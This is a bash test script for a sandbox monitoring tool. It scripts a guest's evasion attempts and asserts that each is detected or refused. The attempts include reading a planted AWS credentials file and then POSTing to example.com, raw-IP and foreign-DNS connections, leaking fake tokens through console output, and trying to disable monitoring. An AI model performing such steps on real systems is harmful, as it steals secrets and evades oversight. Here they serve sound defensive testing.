#!/usr/bin/env bash
# Evasion suite (design §9.5, plan 6 acceptance) on Linux/KVM: scripted
# attempts by a guest to act unseen, each of which must produce its expected
# finding or be refused, with no planted secret reaching the log.
#
# Covered here (the sensors they need exist):
#   direct-IP connection with no DNS        -> net.raw_ip
#   query to a foreign DNS resolver         -> net.foreign_resolver
#   credential read, then upload            -> seq.read_then_send (live + offline)
#   fake private-key banner on the console  -> key body redacted
#   secret in a terminal window title (OSC) -> token redacted
#   run that tries to turn monitoring off   -> refused by the host policy floor
#   event flood (200k audited syscalls)     -> counted (sensor.lost), sensor.health
#   32-bit (i386) binary                    -> cannot run (no IA32 emulation)
# The kernel-sensor cases (killing the relay, io_uring, user namespaces) are
# in proc-e2e.sh.
#
# Usage: evasion-e2e.sh <nanosb binary>
set -euo pipefail
BIN="${1:?usage: evasion-e2e.sh <nanosb binary>}"
NAME="evasion-$$"
HOME_DIR="${NANOSB_HOME:-$HOME/.nanosandbox}"
SBX="$HOME_DIR/sandboxes/$NAME"
# Shaped like real secrets so only the pattern redactor can catch them (none
# is in the sandbox environment, so env seeding does not help).
KEYBODY="b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW"
GHTOKEN="ghp_Zx8Qw2Er4Ty6Ui8Op0As2Df4Gh6Jk8Lz0Xc2"
AWSKEY="wJalrXUtnFEMI/K7MDENG/bPxRfiCYzPLANTED42"

cleanup() { "$BIN" rm -f "$NAME" >/dev/null 2>&1 || true; }
trap cleanup EXIT
cleanup

# Quotes do not survive the VM boot command line, so the script travels base64.
SCRIPT=$(cat <<SH
wget -q -T 5 -O /dev/null http://1.1.1.1/ ; echo "rawip=\$?"
nslookup example.com 9.9.9.9 >/dev/null 2>&1 ; echo "foreign=\$?"
printf -- '-----BEGIN OPENSSH PRIVATE KEY-----\n%s\n-----END OPENSSH PRIVATE KEY-----\n' '$KEYBODY'
printf '\033]0;deploy %s\007\n' '$GHTOKEN'
mkdir -p /root/.aws
printf '[default]\naws_secret_access_key = %s\n' '$AWSKEY' > /root/.aws/credentials
echo ready
sleep 280
SH
)
B64=$(printf '%s' "$SCRIPT" | base64 | tr -d '\n')
"$BIN" run --name "$NAME" --exec --detach --timeout 320 -e "S=$B64" \
  docker.io/library/python:3.12-alpine /bin/sh -c 'echo $S|base64 -d|sh'
for _ in $(seq 1 60); do grep -q '"exec_ready": *true' "$SBX/state.json" 2>/dev/null && break; sleep 1; done
grep -q '"exec_ready": *true' "$SBX/state.json" || { echo "FAIL: exec channel never ready"; exit 1; }
sleep 8   # let the workload's probes finish

# Credential read, then an upload to a destination on the internet.
"$BIN" exec "$NAME" -- cat /root/.aws/credentials >/dev/null
"$BIN" exec "$NAME" -- wget -q -T 5 -O /dev/null --post-data=x http://example.com/upload || true
# Flood: 200k audited syscalls (setgid to the same gid) in a few seconds, far
# above the per-source rate: each becomes a proc.priv event.
"$BIN" exec "$NAME" -- python3 -c '
import os, time
g = os.getgid(); t = time.time()
for _ in range(200000):
    os.setgid(g)
print("flood_secs=%.2f" % (time.time() - t))' || true
# 32-bit syscalls: a tiny 32-bit ELF that only calls exit(0): i386 (int 0x80)
# on an x86_64 guest, ARM EABI (svc #0) on an aarch64 guest.
"$BIN" exec "$NAME" -- python3 -c '
import struct, os, platform
if platform.machine() == "aarch64":
    machine, flags = 40, 0x05000000
    code = struct.pack("<III", 0xe3a07001, 0xe3a00000, 0xef000000)
else:
    machine, flags = 3, 0
    code = bytes([0xb8,1,0,0,0, 0x31,0xdb, 0xcd,0x80])
base = 0x08048000; hdr = 52 + 32
eh = b"\x7fELF" + bytes([1,1,1,0]) + bytes(8) + struct.pack("<HHIIIIIHHHHHH", 2, machine, 1, base + hdr, 52, 0, flags, 52, 32, 1, 0, 0, 0)
ph = struct.pack("<IIIIIIII", 1, 0, base, base, hdr + len(code), hdr + len(code), 5, 0x1000)
open("/tmp/i386", "wb").write(eh + ph + code); os.chmod("/tmp/i386", 0o755)'
set +e
"$BIN" exec "$NAME" -- /tmp/i386 > /tmp/evasion-i386.log 2>&1
I386_RC=$?
set -e
sleep 3
"$BIN" stop "$NAME" >/dev/null 2>&1 || true
for _ in $(seq 1 30); do grep -q '"state": *"stopped"' "$SBX/state.json" 2>/dev/null && break; sleep 1; done

"$BIN" activity verify "$NAME"
"$BIN" activity show "$NAME" --json > /tmp/evasion-events.jsonl
"$BIN" activity detect "$NAME" --json > /tmp/evasion-findings.json

# A run that tries to turn monitoring off under a host policy that requires it.
POLICY_DIR=$(mktemp -d); chmod 700 "$POLICY_DIR"
printf 'enabled: true\n' > "$POLICY_DIR/policy.yml"; chmod 600 "$POLICY_DIR/policy.yml"
set +e
NANOSB_MONITOR_POLICY="$POLICY_DIR/policy.yml" "$BIN" run --name "$NAME-off" --no-monitor --timeout 60 \
  docker.io/library/alpine:latest /bin/true > /tmp/evasion-off.log 2>&1
OFF_RC=$?
set -e
"$BIN" rm -f "$NAME-off" >/dev/null 2>&1 || true

X64_RC=0
echo "--- i386 ELF exit $I386_RC:"; tail -3 /tmp/evasion-i386.log
echo "--- --no-monitor under policy (exit $OFF_RC):"; tail -3 /tmp/evasion-off.log

python3 - "$SBX" "$OFF_RC" "$I386_RC" "$X64_RC" "$KEYBODY" "$GHTOKEN" "$AWSKEY" <<'PY'
import json, os, sys
sbx, off_rc, i386_rc, x64_rc, *secrets = sys.argv[1], int(sys.argv[2]), int(sys.argv[3]), int(sys.argv[4]), *sys.argv[5:]
fail = []
def need(c, what):
    print(("ok   " if c else "FAIL ") + what)
    if not c: fail.append(what)
offline = {f["rule"] for f in json.load(open("/tmp/evasion-findings.json"))}
live = [json.loads(l) for l in open(os.path.join(sbx, "activity", "findings.jsonl")) if l.strip()]
live_rules = {x["finding"]["rule"] for x in live if "finding" in x}
for rule, what in [("net.raw_ip", "direct-IP connection with no DNS"),
                   ("net.foreign_resolver", "query to a foreign DNS resolver"),
                   ("seq.read_then_send", "credential read, then upload")]:
    need(rule in offline, f"{what} -> {rule} (offline)")
    need(rule in live_rules, f"{what} -> {rule} (live, findings.jsonl)")
ev = [json.loads(l) for l in open("/tmp/evasion-events.jsonl")]
need(any(e["kind"] == "pty.chunk" for e in ev), "console output recorded")
for name, sub in [("activity directory", "activity"), ("supervisor logs", "logs")]:
    root = os.path.join(sbx, sub)
    hits = [(f, s[:8]) for f in os.listdir(root) for s in secrets
            if s.encode() in open(os.path.join(root, f), "rb").read()]
    need(not hits, f"key body, window-title token and AWS key absent from the {name} {hits}")
off_log = open("/tmp/evasion-off.log").read()
lost = [e for e in ev if e["kind"] == "sensor.lost"]
need(any(e.get("source") == "host" and "proc" in (e.get("rate_limited") or {}) for e in lost)
     or any(e.get("source") == "proc" for e in lost),
     f"flood is counted, not silently lost ({[{k: e.get(k) for k in ('source','rate_limited','count')} for e in lost][:3]})")
need("sensor.health" in offline, "flood -> sensor.health finding")
need(i386_rc != 0, f"a 32-bit binary (i386 / ARM EABI) cannot run (exit {i386_rc})")
need(off_rc != 0 and "requires activity monitoring" in off_log,
     f"--no-monitor refused by the host policy floor (exit {off_rc})")
sys.exit(1 if fail else 0)
PY
echo "PASS: evasion suite on Linux/KVM"
